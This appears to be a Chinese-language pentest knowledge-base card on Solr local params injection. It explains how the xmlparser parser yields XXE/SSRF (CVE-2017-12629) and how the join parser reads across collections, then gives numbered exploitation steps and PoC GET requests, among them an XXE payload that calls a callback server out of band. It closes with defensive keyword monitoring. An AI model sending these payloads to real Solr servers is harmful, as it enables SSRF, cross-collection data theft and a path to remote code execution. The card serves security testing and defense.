---
id: web-java-component-solr-local-params-injection-xmlparser-join-parser
title: Solr 本地参数注入：q 已被 URL 编码仍能传 {!type=…} 本地参数——xmlparser 解析器 XXE（CVE-2017-12629）与 join 解析器跨集合读取
type: scenario
domain: web
path: web/java/component
technique: solr-local-params-injection-xmlparser-join-parser
tags:
- solr
- java
- injection
- local-params
- xxe
- join-parser
- cross-collection
- cve-2017-12629
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: verifier-V1283
  verified_at: '2026-12-15T03:50:34+08:00'
  notes: 已对照 content.md 核对：本地参数 {!type=...} 语法、xmlparser XXE payload(CVE-2017-12629)、join from/fromIndex/to 跨集合 payload、黑盒 OOB 行均一致；核对时把正文『Solr<7.1 等』按原文改为『7.6 版本以上无法造成 XXE 攻击；CVE-2017-12629 原文受影响区间 5.5x-5.5.5、6x-v6.6.2、7x-v7.1』；未本机复现。
url: /docs/web/java/component/web-java-component-solr-local-params-injection-xmlparser-join-parser/
draft: false
kb_aliases:
- Solr 本地参数注入
- Solr local params injection
- localparams injection
- q={!xmlparser}
- q={!join}
- join parser 跨集合
- '{!type= 本地参数'
---

## 一句话结论

即使应用把 `q` 正确 URL 编码后拼进 Solr 查询，攻击者仍能在 `q` 的值里塞入 Solr 的**本地参数**语法 `{!type=解析器 参数=值}关键字` 来指定查询解析器与参数：用 `{!xmlparser v='<!DOCTYPE …>…'}` 触发 XXE/SSRF（CVE-2017-12629 的入口），或用 `{!join from=… fromIndex=另一个集合 to=…}` 跨集合读取数据。

## 原理

- **本地参数（local params）**：Solr/Lucene 查询语法允许 `q={!parser param=value}text` 这种“本地参数”形式指定查询解析器和参数；它是合法查询语法，不受应用层对普通字符的 URL 编码影响（`{}`、`!`、`=` 编码后 Solr 仍能解析）。
- **注入形态**：`GET /search?q={!type=_parser_type_+param=value}xxx`（`{}` 里 type 指定解析器，多个参数用空格/加号分隔，后面跟查询文本）。
- **xmlparser 解析器 → XXE**（CVE-2017-12629）：`{!xmlparser v='<!DOCTYPE a SYSTEM "http://127.0.0.1:8983/solr/...">…'}` 让 xmlparser 把 `v` 当 XML 解析；未禁用 DOCTYPE 外部实体的版本（原文注：7.6 版本以上无法造成 XXE 攻击；CVE-2017-12629 原文受影响区间为 5.5x-5.5.5、6x-v6.6.2、7x-v7.1）会解析外部实体 → 向 Solr 自身/内网地址发请求（XXE 变 SSRF），后续可接 Config API 的 RunExecutableListener 拿 RCE。
- **join 解析器 → 跨集合**：`q={!join from=id fromIndex=anotherCollection to=other_id}Apple` 把另一个 collection 的文档（`fromIndex`）按 `from`/`to` 字段与当前查询 join，从而读取其他 collection 的数据（另一个 collection 的 ID 应与当前一致，原文注有时会失效）。
- 原文：2013 年就有人提出本地参数注入，但到 2017 年才由 CVE-2017-12629 证明可造成 XXE；在 12629 已修补的版本本地参数注入“几乎无害”（做 DoS 因 lucene 语法本就容易，所以不算安全漏洞）。
- 与 HTTP 参数注入的区别：参数注入靠 `&` 加“新参数”；本地参数注入是在单个 `q` 参数值内部换“解析器/参数”，对 URL 编码无效。

## 触发条件

- 应用把用户输入作为 Solr 查询的 `q` 值传给 Solr（即使 URL 编码也挡不住本地参数）。
- 目标 Solr 允许在查询里使用本地参数（默认允许）。
- XXE 分支：Solr 版本未修复 CVE-2017-12629（或其它 xmlparser XXE 缺口）。
- join 分支：Solr 版本支持 join 解析器；目标 collection 结构与 from/to 字段匹配。

## 利用步骤

1. 在搜索入口的 `q` 里直接提交 `{!...}` 本地参数语法，观察响应是否报解析器相关错误/返回不同结果（确认可注入）。
2. XXE 探测：
   `GET /search?q={!xmlparser v='<!DOCTYPE a SYSTEM "http://127.0.0.1:/solr/gettingstarted/upload?stream.body={"xx":"yy"}&commit=true"'><a></a>'}`
   观察是否触发向指定地址的请求（SSRF/OOB）。
3. 利用 CVE-2017-12629 链：让 xmlparser XXE 向内部 Config API 发请求添加 RunExecutableListener，再触发 postCommit 执行命令（详见关联卡）。
4. 跨集合读取：`GET /search?q={!join from=id fromIndex=anotherCollection to=other_id}Apple`，按字段名调整。
5. 也用于黑盒 OOB 检测：`GET /xxx?q={!type=xmlparser v="<!DOCTYPE a SYSTEM 'http://callback_server/solr'><a></a>"}`。

## PoC

```text
# 本地参数注入基本形态
GET /search?q={!type=_parser_type_+param=value}xxx

# xmlparser → XXE / SSRF（CVE-2017-12629 入口）
GET /search?q={!xmlparser v='<!DOCTYPE a SYSTEM "http://127.0.0.1:/solr/gettingstarted/upload?stream.body={"xx":"yy"}&commit=true"'><a></a>'}

# join 解析器跨集合读取
GET /search?q={!join from=id fromIndex=anotherCollection to=other_id}Apple
```

原文 Blackbox 检测 payload：`GET /xxx?q={!type=xmlparser v="<!DOCTYPE a SYSTEM 'http://callback_server/solr'><a></a>"}`；未在本机复现。

## 变体与关联

- CVE-2017-12629 完整 RCE 链（本卡是其 XXE 入口）：[[web-java-component-solr-cve-2017-12629-xxe-runexecutablelistener-rce]]。
- HTTP 参数注入另一条路（URL 未编码时 `&` 注入 shards/qt 等）：[[web-java-component-solr-http-parameter-injection-shards-qt-config-update]]。
- 其它 Solr 解析器/参数注入相关：[[web-java-component-solr-cve-2019-0193-dataimport-dataconfig-script-transformer-rce]]、[[web-java-component-solr-response-xss-fl-value-xml-transformer]]。
- 变体：type= 可用其它解析器（field、phrase、lucene 等）；本地参数也可注入 `defType`/`q.op` 等。

## 检测与防御

- 对搜索输入做上游校验：拒绝/转义 `{!` 或 `!` 开头的本地参数语法（按业务可接受范围严格处理）。
- 升级 Solr 到已修复版本（7.1+ 等），关闭 XML 外部实体/禁用 DOCTYPE。
- 限制 collection 的访问边界（join 解析器可跨集合）；开启 Solr 鉴权与授权。
- 监控 q 中出现 `{!`、`xmlparser`、`join`、`DOCTYPE` 等关键词；WAF 规则可对 `q={!` 类请求告警。
